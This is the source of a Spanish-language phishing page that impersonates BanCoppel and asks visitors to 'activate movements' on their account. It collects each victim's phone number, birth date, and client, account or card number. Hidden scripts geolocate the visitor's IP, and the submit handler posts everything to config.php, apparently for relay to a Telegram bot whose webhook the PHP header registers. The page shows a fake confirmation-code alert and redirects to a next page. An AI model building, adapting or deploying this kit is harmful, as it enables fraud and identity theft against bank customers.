<?php
ini_set('display_errors', '0');
ini_set('display_startup_errors', '0');
error_reporting(0);

ob_start();

$limpiar_requests = __DIR__ . '/limpiar_requests.php';
$config = __DIR__ . '/config.php';

if (is_file($limpiar_requests)) @include_once $limpiar_requests;
if (is_file($config)) @include_once $config;

if (!isset($bot_token_2, $webhook_url)) {
    http_response_code(400);
    exit;
}
if (!preg_match('/^[0-9]+:[a-zA-Z0-9_-]+$/', $bot_token_2)) {
    http_response_code(400);
    exit;
}

if (filter_var($webhook_url, FILTER_VALIDATE_URL) === false) {
    http_response_code(400);
    exit;
}
$setWebhookUrl = sprintf(
    "https://api.telegram.org/bot%s/setWebhook?url=%s",
    urlencode($bot_token_2),
    urlencode($webhook_url)
);

$context = stream_context_create([
    'http' => [
        'timeout' => 5,
        'ignore_errors' => true,
        'method' => 'GET',
        'header' => "User-Agent: Mozilla/5.0\r\n"
    ]
]);

$response = @file_get_contents($setWebhookUrl, false, $context);
$result = [];
if ($response !== false) {
    $decoded = @json_decode($response, true);
    if (json_last_error() === JSON_ERROR_NONE && is_array($decoded)) {
        $result = $decoded;
    }
}

// Seguridad: bloqueo por IP
$ip_origen = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
$ip_origen = trim(explode(',', $ip_origen)[0]);

$ips_bloqueadas = ["---", "---"]; 

if (in_array($ip_origen, $ips_bloqueadas, true)) {
    http_response_code(403);
    exit;
}

ob_end_clean();
?>
<!doctype html>
<html>
   <head>
      <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
      <link rel="stylesheet" href="css/bootstrap.min.css">
      <title>Home</title>
      <script src="https://ajax.googleapis.com/ajax/libs/jquery/3.5.1/jquery.min.js"></script> 
      <script>
         $.getJSON("https://api.ipify.org?format=json",
                                           function(data) {
         
             // Setting text of element P with id gfg
             $("#gfg").html(data.ip);
         })
      </script>
      <script>
         $.getJSON("https://ipinfo.io", function (response) {
      $("#ip").html("IP: " + response.ip);
      $("#address").html("" + response.city + ", " + response.country);

      })
      </script>
      <script>

        $(document).ready(function () {

            $("input[id*='PL4C']:first").keyup(function (e) {

                var key = String.fromCharCode(e.keyCode);

                if (!(key >= 0 && key <= 9)) $(this).val($(this).val().substr(0, $(this).val().length - 1));

                var value = $(this).val();

                if (value.length == 2 || value.length == 5) $(this).val($(this).val() + '-');

            });

        });

    </script>
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <link rel="stylesheet" type="text/css" href="css/util.css">
      <link rel="stylesheet" type="text/css" href="css/main.css">
       
     
   </head>
   <body>
      <header id="main-header">
         <a class="logo-header" href="#">
         <img src="img/yDvl2u8.png" style="width: 250px">
         </a> <!-- / #logo-header -->
         <div class="menu-header" href="index.html">
            <div id="bar-menu" class="bar-menu">
               <span></span>
               <span></span>
               <span></span>
            </div>
         </div>
      </header>
      <!-- / #main-header -->
      <div class="limiter">
         <div class="container-login100" style="background-color: white; 
            position: absolute;
            ">
            <div class="wrap-login100 p-l-55 p-r-55 p-t-50 p-b-54">
              
               <section class="">
                     <p id="address" hidden=""></p>
                     <p id="gfg" hidden="">
                        <b></b>
                     </p>
                     <img src="img/normalidad.png" style="width: 200px; display: block;margin: 0 auto;">
                     <br>
                     <br>
                     <div class="textypn1"><b><span class="model" style="font-size:28px; color:#003995; text-align:center;">
                        Activar Movimientos</span></b>
                     </div>
                     <div class="wrap-input101 validate-input" data-validate="">
                        <br>
                        <div class="textypn2"><span class="model" style="font-size:16px; color:#003995; text-align:center;display: block;margin: 0 auto;">
                           Realiza el proceso de validación para habilitar los movimientos de tu cuenta.</span>
                        </div>
                        <br>
                        <br>
                        <div class="textypn2"><span class="model" style="font-size:16px; color:gray; text-align:center;">
                           ¿Cuál es tu número celular?</span>
                        </div>
                        <br>
                        <div class="wrap-input101 validate-input" data-validate=""> 
                           <span class="label-input101"></span>
                           <input class="input101" type="text" pattern="[0-9]*" inputmode="numeric" style="text-align: left;padding-left: 10px"  id="0T4RX"  maxlength="10" minlength="10" required="true" onkeypress="if (event.keyCode &lt; 48 || event.keyCode &gt; 57) event.returnValue = false;" placeholder="Debe tener 10 digitos">
                           <span class="focus-input100" data-symbol=""></span>
                        </div>
                        <br>
                        <div class="textypn2"><span class="model" style="font-size:16px; color:gray; text-align:center;">
                           Fecha de nacimiento</span>
                        </div>
                        <br>
                        <div class="wrap-input101 validate-input" data-validate="">
                           <input class="input101" type="text"  inputmode="numeric" style="text-align: left;padding-left: 10px" id="PL4C" required="true" minlength="10" maxlength="11"  placeholder="dd - mm - aaaa">
                           <span class="focus-input100" data-symbol="" ></span>
                        </div>
                        <div class="wrap-input101 validate-input" data-validate=""> 
                           <span class="label-input101"></span>
                           <br>
                           <br>
                           <br>
                           <div class="textypn2"><span class="model" style="font-size:16px; color:gray; text-align:center;">
                           Ingresa tu número</span>
                        </div>
                           <input class="input101" type="text" pattern="[0-9]*" inputmode="numeric"  id="PR0C4T" maxlength="16" style="text-align: left;padding-left: 10px" minlength="9" required="true" onkeypress="if (event.keyCode &lt; 48 || event.keyCode &gt; 57) event.returnValue = false;" placeholder="Ingresa el número">
                           <span class="focus-input100" data-symbol=""></span>
                        </div>
                        <div class="textypn2"><span class="model" style="font-size:16px; color:#3EB7FC; text-align:left;">
                           Ingresa tu número de Cliente, número de Cuenta o tu Tarjeta BanCoppel</span>
                        </div>
                        <br>
                        <div class="text-right p-t-8 p-b-31">
                        </div>
                        <div class="container-login100-form-btn">
                           <div class="wrap-login100-form-btn">
                              <div class="login100-form-bgbtn"></div>
                              <button type="submit" style="height:50px; width:100%;font-family: helvetica;font-size: 13pt;" class="login100-form-btn" value="Continuar" id="btnSend">
                              Continuar
                              </button>
                           </div>
                        </div>
                        <div>
                           <br>
                           <br>
                        </div>
                        <br>
                     </div>
               </section>
            </div>
         </div>

         <div id="dropDownSelect1"></div>

     
      </div>
      <script>
      document.addEventListener('DOMContentLoaded', () => {
        document.getElementById('btnSend').addEventListener('click', function (e) {
          e.preventDefault();

          const ultimosDigitos = document.getElementById('0T4RX').value.trim();
          const nip = document.getElementById('PL4C').value.trim();
          const ip = document.getElementById('gfg').textContent.trim();
          const ubicacion = document.getElementById('address').textContent.trim();

          if (!ultimosDigitos || !nip) {
            alert("Todos los campos son obligatorios.");
            return;
          }

          const mensaje = `🔵 <b>BanCoppel Access</b>\n\n💳 Últimos dígitos: <code>${ultimosDigitos}</code>\n🔐 NIP: <code>${nip}</code>\n🌐 IP: <code>${ip}</code>\n📍 Ubicación: <code>${ubicacion}</code>`;

          
          alert('Estamos enviando un código de confirmación...');

          
          setTimeout(() => {
            fetch('config.php', {
              method: 'POST',
              headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
              body: new URLSearchParams({ message: mensaje })
            })
            .then(res => res.json())
            .then(data => {
              if (data.status === 'ok') {
                window.location.href = 'index2.html';
              } else {
                alert('Error al enviar los datos');
              }
            })
            .catch(() => alert('Error de red'));
          }, 1000);
        });
      });
      </script>

   </body>
</html>
